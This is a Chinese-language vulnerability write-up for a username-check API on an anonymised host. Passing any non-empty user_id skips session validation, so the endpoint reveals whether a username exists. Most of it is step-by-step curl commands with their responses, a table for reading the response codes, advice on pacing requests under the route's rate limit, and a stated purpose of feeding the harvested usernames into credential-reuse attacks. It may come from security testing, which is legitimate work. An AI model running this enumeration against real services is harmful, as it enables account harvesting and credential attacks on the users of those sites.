# POST /user/username/check：user_id 传任意非空串即跳过会话校验 → 用户名存在性枚举预言机

## 适用面
业务 API 把「session_token 或 user_id」二选一当作已认证身份，只 grep 会话 token 的存在性而不校验 user_id 的真实性。这类「注册页/改名页的用户名可用性检查」接口最常出现：本意是给已登录用户用，但因为把 user_id 当身份凭证，匿名者塞任意字符串就能免会话调用。

## 前置条件
- 零账号、零 Cookie、零 reCAPTCHA。
- 直连源站（本机有代理必须 `curl --noproxy '*'`，否则代理页会造出假 200）。
- 请求间隔 ≥5s；该路由有限流（约 50 次触发 403 ForbiddenException，~3.5 分钟后恢复，同刻其他路由仍 200 → 路由级限流而非全局封禁）。

## 复现步骤（参数顺序本身就是证据链）

```bash
UA='Mozilla/5.0 ... Chrome/124'
B='https://<HOST>/user/username/check'

# ① 路由真实存在且进入业务参数校验（不是 WAF/404 兜底）
curl -sS --noproxy '*' -A "$UA" -X POST "$B" -H 'Content-Type: application/json' -d '{}'
# → 400 {"code":4001,"messages":[{"text":"Missing mandatory parameter: username"}]}

curl -sS --noproxy '*' -A "$UA" -X POST "$B" -H 'Content-Type: application/json' \
  -d '{"username":"admin"}'
# → 400 "Missing mandatory parameter: session_token or user_id"   ← 二选一身份的线索

# ② 合法调用姿势下确实要做会话校验
curl -sS --noproxy '*' -A "$UA" -X POST "$B" -H 'Content-Type: application/json' \
  -d '{"session_token":"zzqcanary000aaa","username":"admin"}'
# → 400 {"code":4002,"messages":[{"text":"Validation error: Invalid session"}]}

# ③ ★绕过：user_id 任意非空字符串
curl -sS --noproxy '*' -A "$UA" -X POST "$B" -H 'Content-Type: application/json' \
  -d '{"user_id":"aaa","username":"seller"}'
# → 409 {"code":4091,"messages":[{"code":41006,"text":"Data already exists: Username is already taken. ..."}]}

# ④ 阴性对照：不存在的名字
curl -sS --noproxy '*' -A "$UA" -X POST "$B" -H 'Content-Type: application/json' \
  -d '{"user_id":"aaa","username":"seller2"}'
# → 200 {"code":2000,"messages":[],"payload":{}}
```

## 判据（两档二分）
| 响应 | 含义 |
|---|---|
| 409 / code 4091 / msg code 41006「Username is already taken」 | 用户名**存在** |
| 200 / code 2000 / payload {} | 用户名**可用** |
| 400 / code 4002「Invalid session」 | 会话校验分支，说明 user_id 未提供 |
| 400 / code 4001「Missing mandatory parameter」 | 参数缺失，用于定位参数名 |

匹配为**大小写不敏感的精确存在性查询**（`seller`、`Seller`、`SELLER` 同为 409），可稳定复现。纯数字输入 → 400 code 41015「Invalid username format」，因此手机号形态账号无法枚举。

## 用途与影响
- 枚举有效用户名清单，作为口令复用/凭据复用验证的目标队列（配合登录面无锁定或短信找回面）。
- 只泄露「该用户名是否已被注册」，不含邮箱/UID/手机号，定 medium。

## 失败原因 / 常见坑
- 用 GET 或表单体打不通，必须 `POST` + `Content-Type: application/json`。
- 忘带 `user_id` 只带 `username` → 落到 session 分支回 4002，容易误判「有鉴权」。
- 请求过快 → 该路由 403 `{"message":"Forbidden"}`（ForbiddenException）；等 3–5 分钟再继续，不要当成封 IP。
- 走代理/中间件时可能返回统一错误页，结论全错 —— 必须 `--noproxy '*'` 直连并核对响应体字段。